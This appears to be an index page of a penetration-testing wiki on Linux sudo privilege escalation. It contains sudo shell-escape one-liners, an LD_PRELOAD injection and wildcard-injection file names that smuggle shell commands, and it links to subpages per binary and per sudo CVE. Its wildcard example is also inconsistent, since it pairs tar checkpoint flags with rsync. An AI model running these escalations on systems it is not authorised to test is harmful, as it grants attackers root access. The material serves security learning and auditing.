---
title: "Sudoers Misconfigurations: Sudo Abuse and Linux Privilege Escalation"
description: >-
  Linux sudoers privilege escalation techniques, sudo -l abuse, allowed binaries, symlink abuse, and sudo version vulnerabilities.
icon: terminal
layout:
  title:
    visible: true
---

# Sudoers

Sudoers privilege escalation starts with the commands a user can run through `sudo`. Misconfigured binaries, unsafe script arguments, symlink handling, and vulnerable sudo versions can turn limited sudo rights into a root shell.

## Methodology

* Run `sudo -l` and document every allowed command, target user, and NOPASSWD rule.
* Check GTFOBins for shell escapes, file writes, and argument-controlled execution.
* Review scripts for writable paths, symlink handling, wildcard expansion, and missing file references.
* Check `sudo --version` when the path depends on a known sudo CVE.

## Quick Checks

```bash
sudo -l
sudo --version
```

## Common Sudo Abuses

When `sudo -l` exposes a command, check whether that command can spawn a shell, write files, follow symlinks, load plugins, or expand attacker-controlled wildcards.

```bash
sudo -i
sudo vim -c '!sh'
sudo find . -exec /bin/sh \; -quit
sudo python -c 'import os; os.system("/bin/sh")'
```

### Environment Variable Preservation

If `env_keep` preserves loader variables, `LD_PRELOAD` or `LD_LIBRARY_PATH` can become useful. Confirm the sudoers rule first:

```bash
sudo -l
sudo LD_PRELOAD=/tmp/evil.so program
```

### Wildcard Exploitation

Wildcard abuse appears when a sudo rule runs a command over attacker-controlled filenames, for example backup jobs using `*.conf` or archives using `*`.

```bash
echo 'command' > exploit.conf
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'
sudo /usr/bin/rsync *.conf /backup/
```

<table data-view="cards" data-full-width="false" data-search="false"><thead><tr><th></th><th></th><th></th><th data-hidden data-card-target data-type="content-ref"></th></tr></thead><tbody><tr><td><h3><i class="fa-terminal" style="color:$primary;">:terminal:</i></h3></td><td><h4>Sudo awk</h4></td><td>Sudo (awk) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="sudo-awk-linux-privilege-escalation.md">sudo-awk-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-terminal" style="color:$primary;">:terminal:</i></h3></td><td><h4>Sudo nmap</h4></td><td>Sudo (Nmap) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="sudo-nmap-linux-privilege-escalation.md">sudo-nmap-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-terminal" style="color:$primary;">:terminal:</i></h3></td><td><h4>Sudo perl</h4></td><td>Sudo (Perl) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="sudo-perl-linux-privilege-escalation.md">sudo-perl-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-terminal" style="color:$primary;">:terminal:</i></h3></td><td><h4>Sudo GitPython</h4></td><td>Sudo (GitPython) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="sudo-gitpython-linux-privilege-escalation.md">sudo-gitpython-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-terminal" style="color:$primary;">:terminal:</i></h3></td><td><h4>Sudo Version Vulnerabilities - Linux Privilege Escalation</h4></td><td>Sudo version vulnerability notes for CVE-2019-14287 and CVE-2025-32463 Linux privilege escalation.</td><td><a href="sudo-version-vulnerabilities-linux-privilege-escalation/README.md">sudo-version-vulnerabilities-linux-privilege-escalation/</a></td></tr><tr><td><h3><i class="fa-terminal" style="color:$primary;">:terminal:</i></h3></td><td><h4>Sudo su</h4></td><td>Sudo (su) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="sudo-su-linux-privilege-escalation.md">sudo-su-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-terminal" style="color:$primary;">:terminal:</i></h3></td><td><h4>Sudo knife</h4></td><td>Sudo (Knife) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="sudo-knife-linux-privilege-escalation.md">sudo-knife-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-terminal" style="color:$primary;">:terminal:</i></h3></td><td><h4>Sudo ALL:ALL</h4></td><td>Sudo (ALL:ALL) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="sudo-all-all-linux-privilege-escalation.md">sudo-all-all-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-terminal" style="color:$primary;">:terminal:</i></h3></td><td><h4>Sudo mosh-server</h4></td><td>Sudo (Mosh-Server) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="sudo-mosh-server-linux-privilege-escalation.md">sudo-mosh-server-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-terminal" style="color:$primary;">:terminal:</i></h3></td><td><h4>Sudo iptables</h4></td><td>Sudo (iptables) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="sudo-iptables-linux-privilege-escalation.md">sudo-iptables-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-terminal" style="color:$primary;">:terminal:</i></h3></td><td><h4>Sudo Go</h4></td><td>Sudo (Go) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="sudo-go-linux-privilege-escalation.md">sudo-go-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-terminal" style="color:$primary;">:terminal:</i></h3></td><td><h4>Sudo journalctl</h4></td><td>Sudo (journalctl) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="sudo-journalctl-linux-privilege-escalation.md">sudo-journalctl-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-terminal" style="color:$primary;">:terminal:</i></h3></td><td><h4>Sudo Metasploit</h4></td><td>Sudo (Metasploit) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="sudo-metasploit-linux-privilege-escalation.md">sudo-metasploit-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-terminal" style="color:$primary;">:terminal:</i></h3></td><td><h4>Sudo Missing File</h4></td><td>Sudo (file not found) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="sudo-missing-file-linux-privilege-escalation.md">sudo-missing-file-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-terminal" style="color:$primary;">:terminal:</i></h3></td><td><h4>Sudo bee</h4></td><td>Sudo (bee Binary) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="sudo-bee-binary-linux-privilege-escalation.md">sudo-bee-binary-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-terminal" style="color:$primary;">:terminal:</i></h3></td><td><h4>Sudo bbot</h4></td><td>Sudo (bbot Binary) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="sudo-bbot-binary-linux-privilege-escalation.md">sudo-bbot-binary-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-terminal" style="color:$primary;">:terminal:</i></h3></td><td><h4>Sudo ACL / Symlink</h4></td><td>Sudo ACL / symbolic link notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="sudo-acl-symlink-linux-privilege-escalation.md">sudo-acl-symlink-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-terminal" style="color:$primary;">:terminal:</i></h3></td><td><h4>Sudo Double Symlink</h4></td><td>Sudo (double symbolic link) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="sudo-double-symlink-linux-privilege-escalation.md">sudo-double-symlink-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-terminal" style="color:$primary;">:terminal:</i></h3></td><td><h4>Sudo Backup Symlink</h4></td><td>Sudo (backup binary / symbolic link) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="sudo-backup-binary-symlink-linux-privilege-escalation.md">sudo-backup-binary-symlink-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-terminal" style="color:$primary;">:terminal:</i></h3></td><td><h4>Sudo backy.sh</h4></td><td>Sudo - backy.sh (script) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="sudo-backy.sh-script-linux-privilege-escalation.md">sudo-backy.sh-script-linux-privilege-escalation.md</a></td></tr></tbody></table>
